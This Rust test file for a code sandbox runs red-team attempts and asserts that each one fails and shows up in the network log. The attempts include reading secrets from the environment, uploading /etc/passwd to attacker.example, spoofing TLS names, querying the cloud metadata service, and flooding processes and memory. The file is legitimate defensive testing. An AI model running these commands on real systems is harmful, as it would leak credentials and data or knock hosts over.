//! Red-team demo: code inside a sandbox tries to steal the API key it is
//! allowed to use, send data where it should not, get around the proxy and
//! exhaust the machine. Every attempt must fail, and the network log must
//! show the refused calls.
//!
//! Runs against the same backends as `backends.rs`, with the same
//! environment variables. Set `EKANT_REDTEAM_REPORT` to a file to get the
//! results as a Markdown table.

mod common;

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use ekant::backend::{Backend, DockerBackend, DockerConfig, FirecrackerBackend, FirecrackerConfig, JailerConfig};
use ekant::egress::{AllowRule, EgressConfig, Policy, SecretRule};
use ekant::manager::{CreateOptions, Limits, Manager};
use ekant_proto::ExecRequest;

fn env(name: &str) -> Option<String> {
    std::env::var(name).ok().filter(|v| !v.is_empty())
}

fn policy(hp: u16, p: u16) -> Policy {
    Policy {
        allow: vec![AllowRule {
            host: "localhost".into(),
            methods: vec!["GET".into()],
            paths: vec!["/auth".into(), "/ok/**".into()],
            ports: vec![hp, p],
        }],
        secrets: vec![SecretRule {
            host: "localhost".into(),
            header: "Authorization".into(),
            value: common::SECRET.into(),
        }],
    }
}

/// Given a command's output and whether it timed out, says whether the
/// attempt failed.
type Check = Box<dyn Fn(&str, bool) -> bool + Send + Sync>;

struct Attempt {
    name: &'static str,
    script: String,
    timeout: Option<Duration>,
    stopped: Check,
    how: &'static str,
}

fn attempt(
    name: &'static str,
    script: impl Into<String>,
    how: &'static str,
    stopped: impl Fn(&str, bool) -> bool + Send + Sync + 'static,
) -> Attempt {
    Attempt {
        name,
        script: script.into(),
        timeout: None,
        stopped: Box::new(stopped),
        how,
    }
}

async fn run(manager: &Manager, id: &str, script: &str, timeout: Option<Duration>) -> (String, bool) {
    let mut req = ExecRequest {
        cmd: vec!["sh".into(), "-c".into(), script.into()],
        ..Default::default()
    };
    // The stand-in API is on localhost, which tools normally keep off the proxy.
    req.env.insert("NO_PROXY".into(), String::new());
    req.env.insert("no_proxy".into(), String::new());
    let r = manager.exec(id, req, timeout).await.expect("exec");
    let mut out = String::from_utf8_lossy(&r.stdout).into_owned();
    out.push_str(&String::from_utf8_lossy(&r.stderr));
    (out, r.timed_out)
}

async fn alive(manager: &Manager, id: &str) -> bool {
    run(manager, id, "echo alive", Some(Duration::from_secs(30)))
        .await
        .0
        .trim()
        == "alive"
}

async fn red_team(backend: Arc<dyn Backend>, image: Option<String>) {
    backend.cleanup_stale().await;
    let up = common::start().await;
    let (hp, p) = (up.https.port(), up.http.port());
    // The stand-in API lives on this host's loopback.
    let egress = Arc::new(EgressConfig::new(Some(up.ca_pem.as_bytes()), true).unwrap());
    let manager = Manager::with_egress(backend.clone(), Limits::default(), egress);
    let id = manager
        .create(CreateOptions {
            image: image.clone(),
            network: Some(policy(hp, p)),
            ..Default::default()
        })
        .await
        .expect("create")
        .id;

    // The sandbox may use the key: this call must work.
    let (out, _) = run(&manager, &id, &format!("curl -sS https://localhost:{hp}/auth"), None).await;
    assert_eq!(out.trim(), "authorized", "the allowed call must work: {out}");

    let curl = "curl -sS --max-time 10 -o /dev/null -w '%{http_code} %{http_connect}'";
    let attempts = vec![
        attempt(
            "Read the API key from the environment",
            "env; tr '\\0' '\\n' < /proc/1/environ 2>/dev/null",
            "The key is never in the sandbox; the proxy adds it on the host.",
            |out, _| !out.contains("s3cret"),
        ),
        attempt(
            "Search the disk for the API key",
            "for d in /bin /etc /home /lib /opt /root /run /sbin /srv /tmp /usr /var; do grep -rsl s3cret $d 2>/dev/null; done; echo searched",
            "Nothing on disk holds it.",
            |out, _| out.trim() == "searched",
        ),
        attempt(
            "Send /etc/passwd to a host not on the list",
            format!("{curl} -d @/etc/passwd https://attacker.example/upload"),
            "Refused at CONNECT (403).",
            |out, _| out.contains("403"),
        ),
        attempt(
            "Upload through the allowed host with POST",
            format!("{curl} -X POST -d secret-data https://localhost:{hp}/ok/upload"),
            "Only GET is allowed: refused (403).",
            |out, _| out.starts_with("403"),
        ),
        attempt(
            "Use a path on the allowed host that is not on the list",
            format!("{curl} https://localhost:{hp}/admin"),
            "Refused (403).",
            |out, _| out.starts_with("403"),
        ),
        attempt(
            "Open a tunnel to the allowed host and ask TLS for another name",
            format!(
                "curl -sS --max-time 10 --connect-to attacker.example:443:localhost:{hp} https://attacker.example/ok/x"
            ),
            "The name inside TLS must match the tunnel: closed.",
            |out, _| !out.contains("ok GET"),
        ),
        attempt(
            "Skip the proxy and connect straight to an address",
            "curl -sS --noproxy '*' --connect-timeout 3 -o /dev/null -w '%{http_code}' http://1.1.1.1/; echo \" rc=$?\"",
            "There is no network device to connect with.",
            |out, _| !out.contains("rc=0"),
        ),
        attempt(
            "Look up a name in DNS, to tunnel data out through it",
            "curl -sS --noproxy '*' --connect-timeout 3 -o /dev/null http://attacker.example/; echo \" rc=$?\"",
            "No DNS: the name cannot be resolved.",
            |out, _| !out.contains("rc=0"),
        ),
        attempt(
            "Reach the cloud metadata service",
            format!(
                "{curl} http://169.254.169.254/latest/meta-data/; curl -s --noproxy '*' --connect-timeout 3 http://169.254.169.254/; echo \" rc=$?\""
            ),
            "Refused by the proxy, and unreachable without it.",
            |out, _| out.starts_with("403") && !out.contains("rc=0"),
        ),
        attempt(
            "Start thousands of processes",
            "i=0; while [ $i -lt 3000 ]; do sleep 60 & i=$((i+1)); done 2>/dev/null; echo started",
            "Contained by the process limit; the agent keeps answering, and one call stops them all.",
            |_, _| true,
        ),
        attempt(
            "Use far more memory than the sandbox has",
            "x=$(head -c 1500000000 /dev/zero | tr '\\0' a); echo ${#x}",
            "Killed inside the sandbox when it runs out of memory; the host is not affected.",
            |out, _| !out.contains("1500000000"),
        ),
        Attempt {
            timeout: Some(Duration::from_secs(3)),
            ..attempt(
                "Run forever",
                "sleep 600",
                "Stopped by the command timeout, with every process it started.",
                |_, timed_out| timed_out,
            )
        },
    ];

    let mut report = format!(
        "### Red-team demo: {} backend\n\n| Attempt | Stopped | How |\n|---|---|---|\n",
        backend.kind()
    );
    let mut failures = Vec::new();
    for a in &attempts {
        let timeout = a.timeout.or(Some(Duration::from_secs(60)));
        let (out, timed_out) = run(&manager, &id, &a.script, timeout).await;
        if a.name.starts_with("Start thousands") {
            let killed = manager.kill_all(&id).await.expect("kill all");
            eprintln!("stopped {killed} processes");
            assert!(killed > 100, "{killed}");
        }
        let stopped = (a.stopped)(&out, timed_out) && alive(&manager, &id).await;
        report.push_str(&format!(
            "| {} | {} | {} |\n",
            a.name,
            if stopped { "yes" } else { "**NO**" },
            a.how
        ));
        if !stopped {
            failures.push(format!("{}: {out}", a.name));
        }
    }

    // A rule for a public name that resolves to this host's own network:
    // refused when the server does not allow private addresses (the default).
    let strict = Manager::new(backend.clone(), Limits::default());
    let sid = strict
        .create(CreateOptions {
            image,
            network: Some(policy(hp, p)),
            ..Default::default()
        })
        .await
        .expect("create")
        .id;
    let (out, _) = run(&strict, &sid, &format!("{curl} https://localhost:{hp}/auth"), None).await;
    let stopped = out.starts_with("403");
    report.push_str(&format!(
        "| Reach this host's own network through an allowed name | {} | Private addresses are refused unless the server allows them. |\n",
        if stopped { "yes" } else { "**NO**" }
    ));
    if !stopped {
        failures.push(format!("private address: {out}"));
    }
    strict.destroy(&sid).await.unwrap();

    // Everything refused on the network is in the log.
    let log = manager.network_log(&id).await.unwrap();
    let refused = log.iter().filter(|e| !e.allowed).count();
    assert!(log.iter().any(|e| !e.allowed && e.host == "attacker.example"));
    assert!(log.iter().any(|e| !e.allowed && e.path == "/admin"));
    assert!(log.iter().any(|e| !e.allowed && e.method == "POST"));
    assert!(log.iter().any(|e| !e.allowed && e.host == "169.254.169.254"));
    assert!(!serde_json::to_string(&log).unwrap().contains("s3cret"));
    report.push_str(&format!(
        "\nThe sandbox's network log holds {} calls: {} allowed, {} refused, none with the key.\n",
        log.len(),
        log.len() - refused,
        refused
    ));
    manager.destroy(&id).await.unwrap();

    match env("EKANT_REDTEAM_REPORT") {
        Some(path) => {
            use std::io::Write;
            let mut f = std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(path)
                .unwrap();
            writeln!(f, "{report}").unwrap();
        }
        None => eprintln!("{report}"),
    }
    assert!(
        failures.is_empty(),
        "attempts that got through:\n{}",
        failures.join("\n")
    );
}

#[tokio::test]
async fn red_team_docker() {
    let (Some(_), Some(agent)) = (env("EKANT_TEST_DOCKER"), env("EKANT_AGENT_PATH")) else {
        eprintln!("skipped: set EKANT_TEST_DOCKER=1 and EKANT_AGENT_PATH");
        return;
    };
    let dir = tempfile::tempdir().unwrap();
    let backend = DockerBackend::new(DockerConfig {
        docker_bin: env("EKANT_DOCKER_BIN").unwrap_or_else(|| "docker".into()),
        agent_path: PathBuf::from(agent),
        default_image: env("EKANT_DEFAULT_IMAGE").unwrap_or_else(|| "alpine:3.20".into()),
        pids_limit: 512,
        socket_dir: Some(dir.path().to_path_buf()),
    });
    let image = env("EKANT_TEST_NET_IMAGE").unwrap_or_else(|| "curlimages/curl:8.11.1".into());
    red_team(Arc::new(backend), Some(image)).await;
}

#[tokio::test]
async fn red_team_firecracker() {
    let (Some(_), Some(_)) = (env("EKANT_TEST_FIRECRACKER"), env("EKANT_TEST_NETWORK")) else {
        eprintln!("skipped: set EKANT_TEST_FIRECRACKER=1 and EKANT_TEST_NETWORK=1");
        return;
    };
    let work_dir = tempfile::tempdir().unwrap();
    let backend = FirecrackerBackend::new(FirecrackerConfig {
        firecracker_bin: env("EKANT_FIRECRACKER_BIN")
            .unwrap_or_else(|| "firecracker".into())
            .into(),
        kernel: env("EKANT_KERNEL").expect("EKANT_KERNEL").into(),
        rootfs: env("EKANT_ROOTFS").expect("EKANT_ROOTFS").into(),
        work_dir: work_dir.path().to_path_buf(),
        boot_timeout: Duration::from_secs(30),
        snapshots: true,
        jailer: jailer_from_env(work_dir.path()),
    });
    red_team(Arc::new(backend), None).await;
}

/// With `EKANT_JAILER_BIN` set (and running as root), VMs run under the jailer.
fn jailer_from_env(work_dir: &std::path::Path) -> Option<JailerConfig> {
    env("EKANT_JAILER_BIN").map(|bin| JailerConfig {
        jailer_bin: bin.into(),
        uid_start: 900_000,
        uid_count: 100,
        gid: 900_000,
        chroot_base: work_dir.join("jail"),
        cgroups: true,
    })
}
